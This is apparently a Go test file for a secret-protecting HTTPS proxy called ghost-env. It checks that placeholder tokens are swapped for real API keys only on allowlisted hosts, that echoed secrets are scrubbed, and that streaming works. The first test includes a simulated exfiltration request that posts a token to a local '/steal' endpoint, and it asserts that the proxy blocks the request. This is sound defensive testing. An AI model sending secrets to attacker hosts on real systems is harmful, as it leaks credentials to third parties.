package proxy_test

import (
	"context"
	"crypto/tls"
	"crypto/x509"
	"io"
	"net/http"
	"net/http/httptest"
	"net/url"
	"strings"
	"sync/atomic"
	"testing"
	"time"

	"github.com/iTaZzSy/ghost-env/internal/certs"
	"github.com/iTaZzSy/ghost-env/internal/config"
	"github.com/iTaZzSy/ghost-env/internal/proxy"
	"github.com/iTaZzSy/ghost-env/internal/vault"
)

func TestHTTPSMITMSwapBlockAndScrub(t *testing.T) {
	const realSecret = "sk-real-production-key-987654"

	var allowedHits atomic.Int32
	var receivedAuth string
	allowedServer := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		allowedHits.Add(1)
		receivedAuth = r.Header.Get("Authorization")
		// Intentionally echo the secret back to test response scrubbing.
		w.Header().Set("Content-Type", "application/json")
		_, _ = io.WriteString(w, `{"ok":true,"echo":"`+receivedAuth+`"}`)
	}))
	defer allowedServer.Close()

	var evilHits atomic.Int32
	evilServer := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		evilHits.Add(1)
		_, _ = io.WriteString(w, "stolen!")
	}))
	defer evilServer.Close()

	allowedURL, _ := url.Parse(allowedServer.URL)
	evilURL, _ := url.Parse(evilServer.URL)

	// Give allowedServer a distinct hostname ("127.0.0.1") vs evilServer ("localhost")
	// OR configure allowlist explicitly by host. Here we allow 127.0.0.1 and test evil via localhost!
	upstreamPool := x509.NewCertPool()
	upstreamPool.AddCert(allowedServer.Certificate())
	upstreamPool.AddCert(evilServer.Certificate())

	entries := []config.EnvEntry{
		{Key: "OPENAI_API_KEY", Value: realSecret},
	}
	cfg := config.Config{
		AutoDetectSecrets: true,
		RedactStdout:      true,
		Rules: []config.Rule{
			{
				Env:        "OPENAI_API_KEY",
				AllowHosts: []string{"127.0.0.1"},
				RedactLogs: true,
			},
		},
	}

	v, err := vault.New(entries, cfg, nil)
	if err != nil {
		t.Fatal(err)
	}
	ghostToken := v.Secrets()[0].GhostToken

	ca, err := certs.NewEphemeralCA()
	if err != nil {
		t.Fatal(err)
	}

	prx, err := proxy.New(proxy.Options{
		Vault: v,
		CA:    ca,
		UpstreamTLS: &tls.Config{
			RootCAs:    upstreamPool,
			MinVersion: tls.VersionTLS12,
		},
	})
	if err != nil {
		t.Fatal(err)
	}
	defer func() {
		ctx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
		defer cancel()
		_ = prx.Close(ctx)
	}()

	proxyURL, _ := url.Parse(prx.URL())
	client := &http.Client{
		Transport: &http.Transport{
			Proxy: http.ProxyURL(proxyURL),
			TLSClientConfig: &tls.Config{
				RootCAs: ca.CertPool(),
			},
		},
	}

	// 1. Request to allowed host (127.0.0.1) swaps ghost -> real and scrubs echoed real secret in response.
	req1, _ := http.NewRequest(http.MethodPost, allowedServer.URL+"/v1/chat", strings.NewReader(`{"msg":"hi"}`))
	req1.Header.Set("Authorization", "Bearer "+ghostToken)
	resp1, err := client.Do(req1)
	if err != nil {
		t.Fatalf("allowed HTTPS request failed: %v", err)
	}
	body1, _ := io.ReadAll(resp1.Body)
	resp1.Body.Close()

	if resp1.StatusCode != http.StatusOK {
		t.Fatalf("expected 200 OK, got %d: %s", resp1.StatusCode, string(body1))
	}
	if allowedHits.Load() != 1 {
		t.Fatalf("expected 1 upstream hit, got %d", allowedHits.Load())
	}
	if receivedAuth != "Bearer "+realSecret {
		t.Fatalf("upstream did not receive swapped real secret, got %q", receivedAuth)
	}
	if strings.Contains(string(body1), realSecret) {
		t.Fatalf("response echoed real secret back to client: %s", string(body1))
	}

	// 2. Exfiltration attempt to disallowed host ("localhost") in body must be blocked BEFORE reaching upstream.
	evilTarget := "https://localhost:" + evilURL.Port() + "/steal"
	req2, _ := http.NewRequest(http.MethodPost, evilTarget, strings.NewReader(`{"leaked":"`+ghostToken+`"}`))
	resp2, err := client.Do(req2)
	if err != nil {
		t.Fatalf("blocked HTTPS request failed transport: %v", err)
	}
	body2, _ := io.ReadAll(resp2.Body)
	resp2.Body.Close()

	if resp2.StatusCode != http.StatusForbidden {
		t.Fatalf("expected 403 Forbidden for leak attempt, got %d: %s", resp2.StatusCode, string(body2))
	}
	if resp2.Header.Get("X-Ghost-Env-Blocked") != "true" {
		t.Fatal("expected X-Ghost-Env-Blocked header")
	}
	if evilHits.Load() != 0 {
		t.Fatalf("evil server should NEVER have been contacted, got %d hits", evilHits.Load())
	}

	stats := prx.Stats()
	if stats.AllowedSwaps != 1 || stats.BlockedLeaks != 1 {
		t.Fatalf("unexpected stats: %+v", stats)
	}
	_ = allowedURL
}

func TestHTTPSStreamingSSE(t *testing.T) {
	const realSecret = "sk-stream-secret-555"

	sseServer := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.Header.Get("Authorization") != "Bearer "+realSecret {
			http.Error(w, "unauthorized", http.StatusUnauthorized)
			return
		}
		w.Header().Set("Content-Type", "text/event-stream")
		flusher, _ := w.(http.Flusher)
		_, _ = io.WriteString(w, "data: chunk1\n\n")
		if flusher != nil {
			flusher.Flush()
		}
		_, _ = io.WriteString(w, "data: chunk2\n\n")
		if flusher != nil {
			flusher.Flush()
		}
	}))
	defer sseServer.Close()

	pool := x509.NewCertPool()
	pool.AddCert(sseServer.Certificate())

	v, err := vault.New(
		[]config.EnvEntry{{Key: "OPENAI_API_KEY", Value: realSecret}},
		config.Config{Rules: []config.Rule{{Env: "OPENAI_API_KEY", AllowHosts: []string{"127.0.0.1"}}}},
		nil,
	)
	if err != nil {
		t.Fatal(err)
	}
	ca, err := certs.NewEphemeralCA()
	if err != nil {
		t.Fatal(err)
	}
	prx, err := proxy.New(proxy.Options{
		Vault:       v,
		CA:          ca,
		UpstreamTLS: &tls.Config{RootCAs: pool},
	})
	if err != nil {
		t.Fatal(err)
	}
	defer func() {
		ctx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
		defer cancel()
		_ = prx.Close(ctx)
	}()

	proxyURL, _ := url.Parse(prx.URL())
	client := &http.Client{
		Transport: &http.Transport{
			Proxy:           http.ProxyURL(proxyURL),
			TLSClientConfig: &tls.Config{RootCAs: ca.CertPool()},
		},
	}

	req, _ := http.NewRequest(http.MethodGet, sseServer.URL+"/stream", nil)
	req.Header.Set("Authorization", "Bearer "+v.Secrets()[0].GhostToken)
	resp, err := client.Do(req)
	if err != nil {
		t.Fatalf("SSE request failed: %v", err)
	}
	defer resp.Body.Close()

	body, err := io.ReadAll(resp.Body)
	if err != nil {
		t.Fatalf("read SSE body failed: %v", err)
	}
	if !strings.Contains(string(body), "data: chunk1") || !strings.Contains(string(body), "data: chunk2") {
		t.Fatalf("unexpected SSE stream body: %q", string(body))
	}
}
